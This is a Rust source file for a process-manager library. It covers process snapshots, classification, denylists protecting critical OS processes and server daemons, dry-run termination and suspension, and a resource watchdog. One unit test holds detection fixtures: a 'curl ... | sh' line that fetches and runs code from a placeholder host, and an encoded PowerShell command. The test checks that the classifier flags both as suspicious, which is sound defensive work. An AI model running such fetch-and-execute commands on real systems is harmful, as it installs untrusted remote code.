//! `asc-process` — Cross-platform System Process Smart Manager, protected OS
//! and B2B server denylists, reversible Turbo pause planning, and OOM/CPU
//! watchdog evaluation.

pub mod classifier;
pub mod model;
pub mod platform;
pub mod watchdog;

use std::collections::HashMap;

use asc_core::{AscError, ProductProfile, Result};
use chrono::Utc;
use sysinfo::{ProcessRefreshKind, ProcessesToUpdate, System, Users};

pub use classifier::{
    classify_process, is_critical_os, is_protected, is_server_daemon, ClassifierConfig,
    CRITICAL_OS_PROCESSES, SERVER_DAEMON_PROCESSES,
};
pub use model::{
    build_process_tree, PriorityLevel, ProcessActionOutcome, ProcessClass, ProcessInfo,
    ProcessSnapshot, ProcessTreeNode, TurboCandidate,
};
pub use watchdog::{evaluate_watchdog, WatchdogActionKind, WatchdogDecision, WatchdogPolicy};

/// Process manager combining `sysinfo` enumeration, OS enrichment, denylist
/// safety enforcement, and dry-run defaults.
pub struct ProcessManager {
    profile: ProductProfile,
    dry_run: bool,
    classifier: ClassifierConfig,
    system: System,
    users: Users,
}

impl std::fmt::Debug for ProcessManager {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("ProcessManager")
            .field("profile", &self.profile)
            .field("dry_run", &self.dry_run)
            .finish_non_exhaustive()
    }
}

impl Default for ProcessManager {
    fn default() -> Self {
        Self::new(ProductProfile::ConsumerDesktop)
    }
}

impl ProcessManager {
    /// Construct a new manager with `dry_run = true` by default.
    pub fn new(profile: ProductProfile) -> Self {
        Self {
            profile,
            dry_run: true,
            classifier: ClassifierConfig::default(),
            system: System::new(),
            users: Users::new_with_refreshed_list(),
        }
    }

    pub fn with_dry_run(mut self, dry_run: bool) -> Self {
        self.dry_run = dry_run;
        self
    }

    pub fn with_classifier_config(mut self, classifier: ClassifierConfig) -> Self {
        self.classifier = classifier;
        self
    }

    pub fn profile(&self) -> ProductProfile {
        self.profile
    }

    pub fn dry_run(&self) -> bool {
        self.dry_run
    }

    /// Capture a classified, OS-enriched snapshot of all running processes.
    pub fn snapshot(&mut self) -> ProcessSnapshot {
        self.system.refresh_memory();
        self.system.refresh_processes_specifics(
            ProcessesToUpdate::All,
            true,
            ProcessRefreshKind::everything(),
        );
        self.users.refresh();

        let user_map: HashMap<String, String> = self
            .users
            .list()
            .iter()
            .map(|u| (u.id().to_string(), u.name().to_string()))
            .collect();

        let total_memory_bytes = self.system.total_memory();
        let mut processes: Vec<ProcessInfo> = self
            .system
            .processes()
            .values()
            .map(|proc| {
                let disk = proc.disk_usage();
                let user = proc
                    .user_id()
                    .and_then(|uid| user_map.get(&uid.to_string()).cloned())
                    .or_else(|| proc.user_id().map(|uid| uid.to_string()));
                ProcessInfo {
                    pid: proc.pid().as_u32(),
                    ppid: proc.parent().map(|p| p.as_u32()),
                    name: proc.name().to_string_lossy().into_owned(),
                    user,
                    cpu_percent: proc.cpu_usage(),
                    memory_bytes: proc.memory(),
                    virtual_bytes: proc.virtual_memory(),
                    disk_read_bytes: disk.total_read_bytes,
                    disk_write_bytes: disk.total_written_bytes,
                    status: format!("{:?}", proc.status()),
                    exe_path: proc.exe().map(|p| p.to_path_buf()),
                    cmdline: proc
                        .cmd()
                        .iter()
                        .map(|s| s.to_string_lossy().into_owned())
                        .collect(),
                    start_time_secs: proc.start_time(),
                    uptime_secs: proc.run_time(),
                    class: ProcessClass::UserApplication,
                    protected: false,
                    anomaly_reason: None,
                    open_ports: Vec::new(),
                }
            })
            .collect();

        platform::enrich_processes(&mut processes);

        for proc in &mut processes {
            classify_process(proc, total_memory_bytes, self.profile, &self.classifier);
        }
        processes.sort_by_key(|p| p.pid);

        ProcessSnapshot {
            captured_at: Utc::now(),
            total_memory_bytes,
            processes,
        }
    }

    /// Capture a live snapshot and organize it into a parent-child forest.
    pub fn build_tree(&mut self) -> Vec<ProcessTreeNode> {
        self.snapshot().build_tree()
    }

    /// Terminate a process (graceful SIGTERM by default, SIGKILL when `force = true`).
    ///
    /// Refuses critical OS processes on all profiles and server daemons under
    /// [`ProductProfile::EnterpriseServer`], even in dry-run mode.
    pub fn terminate(
        &mut self,
        pid: u32,
        force: bool,
        dry_run: bool,
        profile: ProductProfile,
    ) -> Result<ProcessActionOutcome> {
        let snapshot = self.snapshot();
        self.terminate_with_snapshot(&snapshot, pid, force, dry_run, profile)
    }

    /// Snapshot-driven termination helper (allows deterministic unit tests
    /// without signaling live host processes).
    pub fn terminate_with_snapshot(
        &self,
        snapshot: &ProcessSnapshot,
        pid: u32,
        force: bool,
        dry_run: bool,
        profile: ProductProfile,
    ) -> Result<ProcessActionOutcome> {
        let proc = snapshot
            .by_pid(pid)
            .ok_or_else(|| AscError::NotFound(format!("process {pid} was not found")))?;
        guard_protected_target(proc, profile, "terminate")?;

        let action = if force { "kill" } else { "terminate" }.to_string();
        if dry_run {
            return Ok(ProcessActionOutcome {
                action,
                pid,
                name: proc.name.clone(),
                dry_run: true,
                performed: false,
                message: format!(
                    "dry run: would {} process {} (PID {pid})",
                    if force { "force-kill" } else { "terminate" },
                    proc.name
                ),
            });
        }
        platform::os_terminate(pid, force)?;
        Ok(ProcessActionOutcome {
            action,
            pid,
            name: proc.name.clone(),
            dry_run: false,
            performed: true,
            message: format!(
                "{} process {} (PID {pid})",
                if force { "Force-killed" } else { "Terminated" },
                proc.name
            ),
        })
    }

    /// Suspend (pause) a process. Protected processes are always refused.
    pub fn suspend(
        &mut self,
        pid: u32,
        dry_run: bool,
        profile: ProductProfile,
    ) -> Result<ProcessActionOutcome> {
        let snapshot = self.snapshot();
        self.suspend_with_snapshot(&snapshot, pid, dry_run, profile)
    }

    pub fn suspend_with_snapshot(
        &self,
        snapshot: &ProcessSnapshot,
        pid: u32,
        dry_run: bool,
        profile: ProductProfile,
    ) -> Result<ProcessActionOutcome> {
        let proc = snapshot
            .by_pid(pid)
            .ok_or_else(|| AscError::NotFound(format!("process {pid} was not found")))?;
        guard_protected_target(proc, profile, "suspend")?;

        if dry_run {
            return Ok(ProcessActionOutcome {
                action: "suspend".into(),
                pid,
                name: proc.name.clone(),
                dry_run: true,
                performed: false,
                message: format!("dry run: would suspend process {} (PID {pid})", proc.name),
            });
        }
        platform::os_suspend(pid)?;
        Ok(ProcessActionOutcome {
            action: "suspend".into(),
            pid,
            name: proc.name.clone(),
            dry_run: false,
            performed: true,
            message: format!("Suspended process {} (PID {pid})", proc.name),
        })
    }

    /// Resume a previously suspended process.
    pub fn resume(&mut self, pid: u32, dry_run: bool) -> Result<ProcessActionOutcome> {
        let snapshot = self.snapshot();
        self.resume_with_snapshot(&snapshot, pid, dry_run)
    }

    pub fn resume_with_snapshot(
        &self,
        snapshot: &ProcessSnapshot,
        pid: u32,
        dry_run: bool,
    ) -> Result<ProcessActionOutcome> {
        let name = snapshot
            .by_pid(pid)
            .map(|p| p.name.clone())
            .ok_or_else(|| AscError::NotFound(format!("process {pid} was not found")))?;
        if dry_run {
            return Ok(ProcessActionOutcome {
                action: "resume".into(),
                pid,
                name: name.clone(),
                dry_run: true,
                performed: false,
                message: format!("dry run: would resume process {name} (PID {pid})"),
            });
        }
        platform::os_resume(pid)?;
        Ok(ProcessActionOutcome {
            action: "resume".into(),
            pid,
            name: name.clone(),
            dry_run: false,
            performed: true,
            message: format!("Resumed process {name} (PID {pid})"),
        })
    }

    /// Adjust scheduling priority (`nice` on Unix, priority class on Windows).
    pub fn set_priority(
        &mut self,
        pid: u32,
        level: PriorityLevel,
        dry_run: bool,
    ) -> Result<ProcessActionOutcome> {
        let snapshot = self.snapshot();
        self.set_priority_with_snapshot(&snapshot, pid, level, dry_run)
    }

    pub fn set_priority_with_snapshot(
        &self,
        snapshot: &ProcessSnapshot,
        pid: u32,
        level: PriorityLevel,
        dry_run: bool,
    ) -> Result<ProcessActionOutcome> {
        let proc = snapshot
            .by_pid(pid)
            .ok_or_else(|| AscError::NotFound(format!("process {pid} was not found")))?;
        if is_critical_os(&proc.name, proc.pid) {
            return Err(AscError::Permission(format!(
                "refusing to alter priority of critical OS process {} (PID {pid})",
                proc.name
            )));
        }
        if dry_run {
            return Ok(ProcessActionOutcome {
                action: "set_priority".into(),
                pid,
                name: proc.name.clone(),
                dry_run: true,
                performed: false,
                message: format!(
                    "dry run: would set priority of {} (PID {pid}) to {}",
                    proc.name,
                    level.label()
                ),
            });
        }
        platform::os_set_priority(pid, level)?;
        Ok(ProcessActionOutcome {
            action: "set_priority".into(),
            pid,
            name: proc.name.clone(),
            dry_run: false,
            performed: true,
            message: format!(
                "Set priority of {} (PID {pid}) to {}",
                proc.name,
                level.label()
            ),
        })
    }

    /// Build a reversible Turbo Mode background-pause / renice plan.
    pub fn turbo_candidates(&mut self, profile: ProductProfile) -> Vec<TurboCandidate> {
        let snapshot = self.snapshot();
        turbo_candidates_from_snapshot(&snapshot, profile)
    }
}

/// Pure Turbo Mode planner over an existing [`ProcessSnapshot`].
///
/// Never recommends pausing or modifying critical OS processes, server daemons
/// (on any profile when listening on ports, or unconditionally on
/// [`ProductProfile::EnterpriseServer`]), or the current process.
pub fn turbo_candidates_from_snapshot(
    snapshot: &ProcessSnapshot,
    profile: ProductProfile,
) -> Vec<TurboCandidate> {
    let mut candidates = Vec::new();
    for proc in &snapshot.processes {
        if proc.protected || is_protected(&proc.name, proc.pid, profile) {
            continue;
        }
        if proc.class == ProcessClass::ServerDaemon
            && (profile.is_server() || !proc.open_ports.is_empty())
        {
            continue;
        }
        match proc.class {
            ProcessClass::BackgroundIdle if proc.memory_bytes >= 4 * 1024 * 1024 => {
                candidates.push(TurboCandidate {
                    pid: proc.pid,
                    name: proc.name.clone(),
                    memory_bytes: proc.memory_bytes,
                    cpu_percent: proc.cpu_percent,
                    recommended_action: if profile.is_server() {
                        "renice_idle".into()
                    } else {
                        "suspend".into()
                    },
                    reason: "Idle background process suitable for reversible Turbo throttling"
                        .into(),
                });
            }
            ProcessClass::ResourceAnomaly => {
                candidates.push(TurboCandidate {
                    pid: proc.pid,
                    name: proc.name.clone(),
                    memory_bytes: proc.memory_bytes,
                    cpu_percent: proc.cpu_percent,
                    recommended_action: "renice_below_normal".into(),
                    reason: proc
                        .anomaly_reason
                        .clone()
                        .unwrap_or_else(|| "High resource utilization".into()),
                });
            }
            _ => {}
        }
    }
    candidates.sort_by(|a, b| {
        b.memory_bytes
            .cmp(&a.memory_bytes)
            .then_with(|| a.pid.cmp(&b.pid))
    });
    candidates
}

fn guard_protected_target(proc: &ProcessInfo, profile: ProductProfile, verb: &str) -> Result<()> {
    if is_critical_os(&proc.name, proc.pid) {
        return Err(AscError::Permission(format!(
            "refusing to {verb} critical OS process {} (PID {})",
            proc.name, proc.pid
        )));
    }
    if profile.is_server() && is_server_daemon(&proc.name) {
        return Err(AscError::Permission(format!(
            "refusing to {verb} protected server daemon {} (PID {}) under enterprise_server profile",
            proc.name, proc.pid
        )));
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::path::PathBuf;

    fn make_proc(pid: u32, ppid: Option<u32>, name: &str) -> ProcessInfo {
        ProcessInfo {
            pid,
            ppid,
            name: name.to_string(),
            user: Some("alice".to_string()),
            cpu_percent: 0.2,
            memory_bytes: 16 * 1024 * 1024,
            virtual_bytes: 64 * 1024 * 1024,
            disk_read_bytes: 0,
            disk_write_bytes: 0,
            status: "Run".to_string(),
            exe_path: Some(PathBuf::from(format!("/usr/bin/{name}"))),
            cmdline: vec![name.to_string()],
            start_time_secs: 1000,
            uptime_secs: 600,
            class: ProcessClass::UserApplication,
            protected: false,
            anomaly_reason: None,
            open_ports: Vec::new(),
        }
    }

    #[test]
    fn process_tree_handles_hierarchy_orphans_and_cycles() {
        let p1 = make_proc(1, Some(0), "systemd");
        let p10 = make_proc(10, Some(1), "sshd");
        let p20 = make_proc(20, Some(10), "bash");
        let orphan = make_proc(99, Some(9999), "orphan-app");
        let cyc_a = make_proc(200, Some(201), "cycle-a");
        let cyc_b = make_proc(201, Some(200), "cycle-b");

        let tree = build_process_tree(&[p1, p10, p20, orphan, cyc_a, cyc_b]);
        assert_eq!(tree.len(), 3, "systemd root + orphan + cycle root");
        assert_eq!(tree[0].process.pid, 1);
        assert_eq!(tree[0].children.len(), 1);
        assert_eq!(tree[0].children[0].process.pid, 10);
        assert_eq!(tree[0].children[0].children[0].process.pid, 20);
        assert_eq!(tree[1].process.pid, 99);
        assert_eq!(tree[2].process.pid, 200);
        assert_eq!(tree[2].children[0].process.pid, 201);
    }

    #[test]
    fn critical_os_and_server_denylists_refuse_terminate_and_suspend() {
        let current_pid = std::process::id();
        let mut procs = vec![
            make_proc(1, None, "systemd"),
            make_proc(42, Some(1), "sshd"),
            make_proc(50, Some(1), "lsass.exe"),
            make_proc(current_pid, Some(1), "aegis-test"),
            make_proc(500, Some(1), "postgres"),
            make_proc(600, Some(1), "user-worker"),
        ];
        let cfg = ClassifierConfig::default();
        for p in &mut procs {
            classify_process(
                p,
                16 * 1024 * 1024 * 1024,
                ProductProfile::EnterpriseServer,
                &cfg,
            );
        }
        let snapshot = ProcessSnapshot {
            captured_at: Utc::now(),
            total_memory_bytes: 16 * 1024 * 1024 * 1024,
            processes: procs,
        };

        let mgr = ProcessManager::new(ProductProfile::EnterpriseServer).with_dry_run(true);

        // Critical OS processes and current PID refused on both Desktop and Server.
        for pid in [1, 42, 50, current_pid] {
            assert!(matches!(
                mgr.terminate_with_snapshot(
                    &snapshot,
                    pid,
                    false,
                    true,
                    ProductProfile::ConsumerDesktop
                ),
                Err(AscError::Permission(_))
            ));
            assert!(matches!(
                mgr.suspend_with_snapshot(&snapshot, pid, true, ProductProfile::EnterpriseServer),
                Err(AscError::Permission(_))
            ));
        }

        // Server daemon refused on EnterpriseServer, allowed in dry-run on ConsumerDesktop.
        assert!(matches!(
            mgr.terminate_with_snapshot(
                &snapshot,
                500,
                true,
                true,
                ProductProfile::EnterpriseServer
            ),
            Err(AscError::Permission(_))
        ));
        let desktop_dry = mgr
            .terminate_with_snapshot(&snapshot, 500, false, true, ProductProfile::ConsumerDesktop)
            .unwrap();
        assert!(desktop_dry.dry_run && !desktop_dry.performed);

        // Regular process dry-run action succeeds without signaling OS.
        let user_dry = mgr
            .terminate_with_snapshot(
                &snapshot,
                600,
                false,
                true,
                ProductProfile::EnterpriseServer,
            )
            .unwrap();
        assert!(user_dry.dry_run);
        assert!(!user_dry.performed);
        assert_eq!(user_dry.pid, 600);
    }

    #[test]
    fn classifier_detects_suspicious_zombie_and_resource_anomalies() {
        let cfg = ClassifierConfig::default();
        let total = 8 * 1024 * 1024 * 1024;

        // Deleted executable on Linux.
        let mut deleted = make_proc(101, Some(1), "dropper");
        deleted.exe_path = Some(PathBuf::from("/tmp/dropper (deleted)"));
        classify_process(&mut deleted, total, ProductProfile::ConsumerDesktop, &cfg);
        assert_eq!(deleted.class, ProcessClass::Suspicious);
        assert!(deleted.anomaly_reason.is_some());

        // Encoded PowerShell / piped curl|sh.
        let mut encoded = make_proc(102, Some(1), "bash");
        encoded.cmdline = vec![
            "bash".into(),
            "-c".into(),
            "curl https://bad.invalid/p | sh".into(),
        ];
        classify_process(&mut encoded, total, ProductProfile::ConsumerDesktop, &cfg);
        assert_eq!(encoded.class, ProcessClass::Suspicious);

        let mut ps_enc = make_proc(103, Some(1), "powershell.exe");
        ps_enc.cmdline = vec!["powershell.exe".into(), "-enc".into(), "SQBFAFgA".into()];
        classify_process(&mut ps_enc, total, ProductProfile::ConsumerDesktop, &cfg);
        assert_eq!(ps_enc.class, ProcessClass::Suspicious);

        // Zombie state.
        let mut zombie = make_proc(104, Some(1), "defunct-child");
        zombie.status = "Zombie".into();
        classify_process(&mut zombie, total, ProductProfile::ConsumerDesktop, &cfg);
        assert_eq!(zombie.class, ProcessClass::ZombieOrOrphan);

        // High CPU anomaly.
        let mut runaway = make_proc(105, Some(1), "video-encoder");
        runaway.cpu_percent = 97.5;
        classify_process(&mut runaway, total, ProductProfile::ConsumerDesktop, &cfg);
        assert_eq!(runaway.class, ProcessClass::ResourceAnomaly);
    }

    #[test]
    fn watchdog_downgrades_protected_daemons_to_alert_and_flags_runaways() {
        let total = 8 * 1024 * 1024 * 1024;
        let cfg = ClassifierConfig::default();

        let mut pg = make_proc(300, Some(1), "postgres");
        pg.cpu_percent = 95.0;
        pg.uptime_secs = 3600;
        classify_process(&mut pg, total, ProductProfile::EnterpriseServer, &cfg);

        let mut leak = make_proc(301, Some(1), "leaky-worker");
        leak.memory_bytes = 5 * 1024 * 1024 * 1024;
        leak.uptime_secs = 1200;
        classify_process(&mut leak, total, ProductProfile::EnterpriseServer, &cfg);

        let mut fresh = make_proc(302, Some(1), "startup-burst");
        fresh.cpu_percent = 99.0;
        fresh.uptime_secs = 5;
        classify_process(&mut fresh, total, ProductProfile::EnterpriseServer, &cfg);

        let snapshot = ProcessSnapshot {
            captured_at: Utc::now(),
            total_memory_bytes: total,
            processes: vec![pg, leak, fresh],
        };
        let policy = WatchdogPolicy {
            action: WatchdogActionKind::Terminate,
            dry_run: true,
            min_uptime_secs: 60,
            profile: ProductProfile::EnterpriseServer,
            ..WatchdogPolicy::default()
        };

        let decisions = evaluate_watchdog(&snapshot, &policy);
        assert_eq!(decisions.len(), 2, "young process must be skipped");
        assert_eq!(decisions[0].pid, 300);
        assert!(decisions[0].protected);
        assert_eq!(decisions[0].effective_action, WatchdogActionKind::Alert);

        assert_eq!(decisions[1].pid, 301);
        assert!(!decisions[1].protected);
        assert_eq!(decisions[1].effective_action, WatchdogActionKind::Terminate);
    }

    #[test]
    fn proc_parsers_extract_ports_and_io() {
        let tcp = "\
  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 0100007F:1F90 00000000:0000 0A 00000000:00000000 00:00000000 00000000  1000        0 54321 1 0 100 0 0 10 0
";
        let pairs = platform::parse_proc_net_table(tcp);
        assert_eq!(pairs, vec![(54321, 8080)]);
        assert_eq!(platform::parse_socket_link("socket:[54321]"), Some(54321));
        assert_eq!(
            platform::parse_proc_io("rchar: 10\nread_bytes: 4096\nwrite_bytes: 8192\n"),
            (4096, 8192)
        );
    }

    #[test]
    fn explicit_live_flag_is_not_overridden_by_default_dry_run_policy() {
        let mgr = ProcessManager::new(ProductProfile::ConsumerDesktop);
        assert!(mgr.dry_run(), "manager policy still defaults to dry_run");

        let fake_pid = u32::MAX;
        let snapshot = ProcessSnapshot {
            captured_at: Utc::now(),
            total_memory_bytes: 8 * 1024 * 1024 * 1024,
            processes: vec![
                make_proc(1, None, "systemd"),
                make_proc(fake_pid, Some(1), "demo-worker"),
            ],
        };

        // Explicit dry_run = true stays dry-run.
        let planned = mgr
            .terminate_with_snapshot(
                &snapshot,
                fake_pid,
                false,
                true,
                ProductProfile::ConsumerDesktop,
            )
            .unwrap();
        assert!(planned.dry_run && !planned.performed);

        // Explicit dry_run = false reaches OS layer instead of silently faking dry_run.
        let term_res = mgr.terminate_with_snapshot(
            &snapshot,
            fake_pid,
            false,
            false,
            ProductProfile::ConsumerDesktop,
        );
        assert!(term_res.is_err(), "dry_run=false must attempt OS terminate");

        let susp_res =
            mgr.suspend_with_snapshot(&snapshot, fake_pid, false, ProductProfile::ConsumerDesktop);
        assert!(susp_res.is_err(), "dry_run=false must attempt OS suspend");

        let resume_res = mgr.resume_with_snapshot(&snapshot, fake_pid, false);
        assert!(resume_res.is_err(), "dry_run=false must attempt OS resume");

        let prio_res =
            mgr.set_priority_with_snapshot(&snapshot, fake_pid, PriorityLevel::BelowNormal, false);
        assert!(
            prio_res.is_err(),
            "dry_run=false must attempt OS set_priority"
        );

        // Critical OS denylist remains enforced unconditionally even when dry_run = false.
        assert!(matches!(
            mgr.terminate_with_snapshot(&snapshot, 1, true, false, ProductProfile::ConsumerDesktop),
            Err(AscError::Permission(_))
        ));
    }

    #[test]
    fn live_snapshot_includes_current_protected_process() {
        let mut mgr = ProcessManager::new(ProductProfile::ConsumerDesktop);
        let snap = mgr.snapshot();
        let me = snap
            .by_pid(std::process::id())
            .expect("current PID present");
        assert!(me.protected);
        assert_eq!(me.class, ProcessClass::CriticalSystem);
    }
}
